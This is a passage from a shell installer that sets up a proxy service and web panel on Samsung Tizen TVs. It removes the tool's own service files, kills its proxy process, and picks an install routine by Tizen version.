    echo "panel did not answer; check $APP_DIR/rootboot.log, watchdog.log, app.log on the TV" >&2
    exit 1
  fi

  if [ "$ENABLE_PROXY" -ne 1 ]; then
    local cleanup
    cleanup="$(cat <<'EOF'
rm -f '/opt/usr/home/owner/.config/systemd/user/samxraytv-proxy.service' '/opt/usr/home/owner/.config/systemd/user/default.target.wants/samxraytv-proxy.service'
for p in /proc/[0-9]*; do
  [ -d "$p" ] || continue
  c=$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null) || continue
  case "$c" in
    *samxraytv-proxy.dll*) kill "${p#/proc/}" 2>/dev/null || true ;;
  esac
done
EOF
)"
    tv_sh "$cleanup"
  fi
  echo "==> panel OK"
  ensure_tv_app
  echo "==> installed. open http://$TV_IP:18080 and sign in with the panel password."
}

case "$PLATFORM_MAJOR" in
  4)
    install_tizen4 0
    ;;
  5)
    if [ "$TRY_TIZEN5" -eq 1 ]; then
      echo "==> Tizen 5.x: experimental probe (persistent root is not guaranteed)"
      install_tizen4 1
    else
      tizen5_guide
      exit 3
    fi
    ;;
  *)
    if [ "$PLATFORM_MAJOR" -ge 6 ]; then
      install_tizen6
    else
      echo "error: unsupported Tizen $PLATFORM (supported: 4.x, 5.x experimental, 6.0+)." >&2
      exit 1
    fi
    ;;
esac
